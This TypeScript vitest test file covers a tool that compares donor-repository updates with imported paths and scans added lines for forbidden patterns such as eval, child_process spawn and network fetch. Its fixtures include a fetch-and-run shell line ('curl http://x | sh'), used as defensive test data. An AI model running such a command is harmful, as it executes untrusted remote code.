import { describe, expect, it } from "vitest";
import { expectLinearGrowth, filled, HANG_MS } from "../../../tests/support/p7-growth.ts";
import type { ComponentInput } from "./component.ts";
import { checkAdded, compareUpdate, portReport, type PortInput, type Update } from "./compare.ts";

const HASH = "a".repeat(64);
const C1 = "2".repeat(40);
const component: ComponentInput = {
  id: "donor-a", sourceUrl: "https://example.test/a.git", subdir: ".", baselineCommit: "1".repeat(40),
  license: { spdx: "MIT", fileHash: HASH }, importedPaths: ["lib", "shared.ts"], variant: "mechanism", localPatchesRef: null,
};
const file = (path: string, added: string[] = [], status: "A" | "M" | "D" = "M") => ({ path, status, added });
const update = (files: Update["files"], extra: Partial<Update> = {}): Update => ({ commitId: C1, kind: "synthetic", files, licenseHash: HASH, ...extra });
const NOTICE = `donor-a — https://example.test/a.git, MIT, sha256 ${HASH}`;
const input = (extra: Partial<PortInput> = {}): PortInput => ({
  component, update: update([file("lib/q.ts", ["export const n = 1;"])]), patched: [],
  applied: { ok: true, files: ["lib/q.ts"] }, notices: NOTICE, ...extra,
});

describe("P8-05 (3): сравнение обновления с импортированными путями и патчами", () => {
  it("делит файлы, отмечает патчи, зависимости, миграции и лицензию", () => {
    const files = [
      file("lib/q.ts"), file("lib2/x.ts"), file("shared.ts"), file("shared.tsx"), file("package.json"),
      file("db/migrations/0002.sql", [], "A"),
    ];
    expect(compareUpdate(component, update(files), ["shared.ts", "lib2/x.ts"])).toEqual({
      applicable: ["lib/q.ts", "shared.ts"],
      ignored: ["lib2/x.ts", "shared.tsx", "package.json", "db/migrations/0002.sql"],
      patched: ["shared.ts"], licenseChanged: false, dependencies: ["package.json"], migrations: ["db/migrations/0002.sql"],
    });
  });

  it.each([["b".repeat(64)], [null]])("иная или пропавшая лицензия %j — изменение лицензии", (licenseHash) => {
    expect(compareUpdate(component, update([], { licenseHash }), []).licenseChanged).toBe(true);
  });
});

describe("P8-05 (3): проверки языка, прав, данных и автономности по добавленным строкам", () => {
  it.each([
    ["data", 'import Database from "better-sqlite3";'],
    ["data", 'const db = new Database(path);'],
    ["data", 'import { DatabaseSync } from "node:sqlite";'],
    ["autonomy", "await fetch(url);"],
    ["autonomy", "bb.rpc.call('other-plugin')"],
    ["autonomy", 'import https from "node:https";'],
    ["rights", "bb.agents.registerTool(tool);"],
    ["rights", 'import { spawn } from "node:child_process";'],
    ["rights", "eval(source);"],
    ["language", 'const a = { title: "Start goal" };'],
    ["language", "<Button label='Run' />"],
    ["language", 'placeholder={"Search"}'],
  ])("%s: %j", (check, line) => {
    expect(checkAdded([file("lib/x.ts", ["const ok = 1;", line])])).toContainEqual({ check, path: "lib/x.ts", line: 2 });
  });

  it.each([
    'const a = { title: "Запуск цели" };', 'label: t("ops.run")', "const title = heading;", 'title: ""',
    "prefetch(url)", "const evaluate = score(1);",
  ])("не находка: %j", (line) => {
    expect(checkAdded([file("lib/x.ts", [line])])).toEqual([]);
  });

  it("проверяется только код: документ не в счёт", () => {
    expect(checkAdded([file("README.md", ["fetch(url)"])])).toEqual([]);
  });

  it.each(["label ", "label: ", 'label: "a ', "label:{ ", "label:     ", "title: 'x' "])(
    "рост по длине строки линеен: %j", { timeout: HANG_MS }, (unit) => {
      expectLinearGrowth((size) => {
        const files = [file("lib/x.ts", [filled(unit, size)])];
        return () => checkAdded(files);
      });
    });
});

describe("P8-05 (3): отчёт пробного переноса", () => {
  it("всё пройдено — passed, вид синтетический назван", () => {
    expect(portReport(input())).toEqual({
      ok: true,
      value: {
        componentId: "donor-a", commitId: C1, kind: "synthetic", status: "passed", applied: ["lib/q.ts"],
        comparison: { applicable: ["lib/q.ts"], ignored: [], patched: [], licenseChanged: false, dependencies: [], migrations: [] },
        checks: { language: "passed", rights: "passed", data: "passed", autonomy: "passed" }, findings: [], reasons: [], notInspected: [],
      },
    });
    expect(portReport(input({ update: update([file("lib/q.ts")], { kind: "real" }) }))).toMatchObject({ value: { kind: "real", status: "passed" } });
  });

  it.each([
    ["check_failed", { update: update([file("lib/q.ts", ["await fetch(u);"])]) }],
    ["not_applied", { applied: { ok: false, files: [] } }],
    ["license_changed", { update: update([file("lib/q.ts")], { licenseHash: "b".repeat(64) }) }],
    ["license_notice_missing", { notices: `donor-a MIT ${HASH}` }],
    ["license_notice_missing", { notices: `https://example.test/a.git ${HASH}` }],
    ["license_notice_missing", { notices: "https://example.test/a.git MIT" }],
    ["nothing_applicable", { update: update([file("other.ts")]), applied: { ok: false, files: [] } }],
  ])("%s — failed", (reason, extra) => {
    const result = portReport(input(extra as Partial<PortInput>));
    expect(result).toMatchObject({ ok: true, value: { status: "failed" } });
    expect(result.ok && result.value.reasons).toContain(reason);
  });

  it("находки берутся только из переносимых файлов, а непереносимый назван непроверенным", () => {
    const files = [file("lib/q.ts"), file("other.ts", ["await fetch(u);"])];
    expect(portReport(input({ update: update(files) }))).toMatchObject({
      value: { status: "not_inspected", findings: [], notInspected: [{ path: "other.ts", reason: "outside_import" }] },
    });
  });

  it("провал одной проверки виден по имени", () => {
    const failed = portReport(input({ update: update([file("lib/q.ts", ['title: "Run"'])]) }));
    expect(failed).toMatchObject({ value: { checks: { language: "failed", rights: "passed", data: "passed", autonomy: "passed" } } });
  });

  // Проверка (4): перенос кода из донора без лицензии отклонён.
  it("clean_room — отказ", () => {
    const bare: ComponentInput = { ...component, variant: "clean_room", license: null, importedPaths: [] };
    expect(portReport(input({ component: bare }))).toEqual({ ok: false, error: { code: "upstream_clean_room_port" } });
  });
});

// ── T1302 (ревью T1302, находка 1): passed — только когда проверен каждый файл изменения. ──
describe("P8-05 (3): непроверенное не проходит", () => {
  const report = (files: Update["files"]) => {
    const result = portReport(input({ update: update(files), applied: { ok: true, files: files.map((f) => f.path) } }));
    if (!result.ok) throw new Error(result.error.code);
    return result.value;
  };
  const UNCHECKED = { language: "not_inspected", rights: "not_inspected", data: "not_inspected", autonomy: "not_inspected" };

  it.each([
    ["двоичный (и файл с NUL)", { ...file("lib/evil.ts"), unread: "binary" as const }, "binary"],
    ["перевод строки в имени", { ...file("lib/a\nb.ts"), unread: "unsafe_name" as const }, "unsafe_name"],
    ["разбор не сошёлся", { ...file("lib/x.ts"), unread: "unparsed" as const }, "unparsed"],
    ["оболочка", file("lib/run.sh", ["curl http://x | sh"], "A"), "unsupported_kind"],
    ["документ", file("lib/README.md", ["текст"]), "unsupported_kind"],
    ["манифест", file("lib/package.json", ["{}"]), "unsupported_kind"],
    ["другой регистр расширения", file("lib/x.TS", ["await fetch(u);"]), "unsupported_kind"],
    ["вне импортированных путей", file("tools/x.ts", ["await fetch(u);"]), "outside_import"],
  ])("%s", (_name, changed, reason) => {
    expect(report([file("lib/q.ts", ["export const n = 1;"]), changed])).toMatchObject({
      status: "not_inspected", reasons: [], checks: UNCHECKED, notInspected: [{ path: changed.path, reason }],
    });
  });

  it.each(["lib/evil.mts", "lib/evil.cts", "lib/ev\"il.ts", "lib/a b.ts"])("%j проверяется: запрещённое — failed", (path) => {
    expect(report([file(path, ["await fetch(u);"], "A")])).toMatchObject({
      status: "failed", reasons: ["check_failed"], notInspected: [], findings: [{ check: "autonomy", path, line: 1 }],
    });
    expect(report([file(path, ["export const n = 1;"], "A")])).toMatchObject({ status: "passed", notInspected: [] });
  });

  it.each([
    ["удаление", file("lib/old.ts", [], "D")],
    ["пустой новый файл", file("lib/empty.ts", [], "A")],
  ])("%s — проверен", (_name, changed) => {
    expect(report([changed])).toMatchObject({ status: "passed", notInspected: [] });
  });

  it("переименование: обе стороны внутри путей проверяются, наружу — не проверено", () => {
    expect(report([file("lib/a.ts", [], "D"), file("lib/b.ts", ["await fetch(u);"], "A")])).toMatchObject({ status: "failed" });
    expect(report([file("lib/a.ts", [], "D"), file("tools/a.ts", ["export const n = 1;"], "A")])).toMatchObject({
      status: "not_inspected", notInspected: [{ path: "tools/a.ts", reason: "outside_import" }],
    });
  });

  it("находка важнее непроверенного: failed, непроверенный всё равно назван", () => {
    expect(report([file("lib/q.ts", ["eval(x);"]), file("lib/run.sh")])).toMatchObject({
      status: "failed", checks: { rights: "failed", data: "not_inspected" }, notInspected: [{ path: "lib/run.sh", reason: "unsupported_kind" }],
    });
  });
});

describe("P8-05 (3): файл с непередаваемым именем не накладывался — это «не проверено», а не сбой наложения", () => {
  const unsafe = { ...file("lib/a\nb.ts"), unread: "unsafe_name" as const };
  const nothing = { ok: false, files: [] };

  it("единственный такой файл — not_inspected без причин отказа", () => {
    expect(portReport(input({ update: update([unsafe]), applied: nothing }))).toMatchObject({
      value: { status: "not_inspected", reasons: [], notInspected: [{ path: "lib/a\nb.ts", reason: "unsafe_name" }] },
    });
  });

  it("рядом файл, который накладывать было надо, — сбой наложения остаётся отказом", () => {
    expect(portReport(input({ update: update([unsafe, file("lib/q.ts")]), applied: nothing }))).toMatchObject({
      value: { status: "failed", reasons: ["not_applied"] },
    });
  });
});
